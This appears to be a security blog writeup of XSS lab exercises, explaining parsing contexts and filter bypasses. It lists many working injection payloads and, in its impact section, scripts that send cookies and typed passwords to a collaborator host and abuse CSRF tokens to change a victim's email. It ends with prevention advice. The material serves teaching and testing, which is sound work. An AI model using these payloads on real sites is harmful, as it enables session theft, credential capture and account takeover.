---
title: "Cross-Site Scripting: Contexts, Payloads, and Impact"
description: "Reflected, stored, and DOM-based XSS: choosing payloads by context, defeating filters, and turning script execution into session theft."
category: "web-application"
date: 2026-02-24
tags: ["xss", "javascript", "csrf"]
featured: false
draft: false
---

Cross-site scripting is a disagreement between application and browser about where data ends and code begins. Whether a payload executes depends less on how malicious it looks than on the parsing context: an HTML body, attribute, JavaScript string, template literal, or URL scheme. The labs behind this writeup cover those contexts, the filter bypasses needed when obvious payloads are blocked, and the impact chain — stolen sessions, captured passwords, and CSRF through the victim's browser.

## Overview

XSS is usually classified by where the payload lives:

- **Reflected:** the payload is echoed from the current request and executes when the victim follows a crafted link.
- **Stored:** the payload is persisted — a comment, profile, or filename — and executes for every viewer.
- **DOM-based:** client-side JavaScript reads from an attacker-controlled source (`location.search`, `location.hash`, `document.referrer`) and writes it to a dangerous sink (`innerHTML`, `document.write`, `eval`, or an attribute).

In every case, script runs in the application's origin and can read the DOM, issue authenticated requests, and exfiltrate data.

## How it works

### Context determines the payload

HTML and JavaScript are separate grammars with different escaping rules. In an HTML body, `<script>alert(1)</script>` executes directly. Inside a quoted attribute, angle brackets are often encoded, so the payload must break out with a quote and add an event handler. In a JavaScript string, the attacker closes the string or escapes the script block; in a template literal, `${...}` needs no quote at all; in an `href`, `javascript:` is enough.

DOM XSS has the same problem on the client. The source may be valid input; the flaw is the sink. `document.write` with `location.search` is a classic, as is jQuery's `$()` fed from `location.hash`; `textContent` would neutralize the same source.

### Filters and bypasses

Filters usually fail for one of three reasons: a blocklist allows other tags (`<svg>`, `<body>`, custom elements); a replacement only handles the first occurrence, so an extra angle bracket pair consumes it; or backslashes are left unescaped, letting `\"` cancel the application's escaping. Against a WAF, fuzz tags and attributes with Intruder instead of guessing at a universal payload.

## Walkthrough highlights

The simplest cases accept a script tag verbatim:

```html
<script>alert(1)</script>
```

When the reflection lands inside an `<img src>` built by `document.write`, break out of the attribute:

```html
"><svg onload=alert(1)>
```

A variant writes into a `<select>` element, so the payload must close the element before injecting:

```html
product?productId=1&storeId="></select><img src=1 onerror=alert(1)>
```

AngularJS evaluates expressions inside `ng-app` templates even with encoded angle brackets; constructor access reaches `Function`:

```js
{{constructor.constructor('alert(1)')()}}
```

Reflected DOM XSS can hide in a JSON response consumed by `eval()`. Because the server escapes quotes but not backslashes, a leading backslash neutralizes the escaping:

```js
\"-alert(1)}//
```

Stored DOM XSS sometimes relies on a one-shot replacement. Prefixing the comment with `<>` consumes the single angle-bracket replacement, leaving the real payload intact:

```html
<><img src=1 onerror=alert(1)>
```

Context escapes follow the same logic. Where single quotes are escaped but angle brackets are not, closing the script block is easiest:

```html
</script><script>alert(1)</script>
```

Where angle brackets are encoded, arithmetic breaks out of the string:

```js
'-alert(1)-'
```

When both quotes and backslashes are handled, a backslash trick plus a comment can still terminate the expression:

```js
\'-alert(1)//
```

Template literals need no quotes at all:

```js
${alert(1)}
```

WAF bypasses often reduce to the one tag or attribute the rule forgot. `<body onresize=print()>` can be triggered from a resizing iframe; if only custom elements survive, an `onfocus` handler plus a URL fragment works:

```html
<xss id=x tabindex=1 onfocus=alert(1)></xss>
```

If SVG markup is permitted, `<animatetransform onbegin=alert(1)>` executes without user interaction.

### From execution to impact

Cookie theft is a one-line exfiltration, provided the session cookie is not `HttpOnly`:

```js
fetch('https://YOUR-COLLABORATOR-ID.oastify.com', {
  method: 'POST',
  mode: 'no-cors',
  body: document.cookie
});
```

Password capture can be done by injecting convincing input fields that post their values as soon as the victim types:

```html
<input name=username id=username>
<input type=password name=password onchange="fetch('https://YOUR-COLLABORATOR-ID.oastify.com',{method:'POST',mode:'no-cors',body:username.value+':'+this.value})">
```

XSS also defeats CSRF tokens, because the script can read the token from the page and submit the form in the victim's session:

```js
var req = new XMLHttpRequest();
req.onload = function () {
  var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
  var change = new XMLHttpRequest();
  change.open('post', '/my-account/change-email', true);
  change.send('csrf=' + token + '&email=attacker@example.com');
};
req.open('get', '/my-account', true);
req.send();
```

Even a strict CSP can fail to stop data theft: dangling markup injects an unclosed tag that captures the rest of the page — including a CSRF token — and sends it to the attacker when the browser closes it.

## Detection and prevention

- Apply context-aware output encoding at every insertion point; rely on templating engines that auto-escape by default.
- Avoid dangerous sinks (`innerHTML`, `document.write`, `eval`); prefer `textContent`, `createElement`, and safe DOM APIs.
- Sanitize rich HTML with a maintained library such as DOMPurify, and validate URL schemes in `href` and `src`.
- Deploy a strict CSP with nonces or hashes, no `unsafe-inline`, and `Trusted Types` where supported. Treat CSP as defense in depth, not a substitute for encoding.
- Mark session cookies `HttpOnly`, `Secure`, and `SameSite`, and rotate sessions after login.
- Do not build filter blocklists from known payloads; fuzz your own controls and fix the parsing gap rather than the string.
- Monitor for out-of-band callbacks and unexpected script tags in stored content.

## Key takeaways

- The context decides the payload. Always identify the parsing context before choosing a vector.
- Filters usually fail at an edge: an allowed tag, a first-occurrence replacement, or an unescaped backslash.
- DOM XSS lives in the sink, not the source; the same input is harmless in `textContent` and dangerous in `innerHTML`.
- XSS is rarely the end state. It is a pivot to session hijacking, credential theft, and CSRF that bypasses every token.
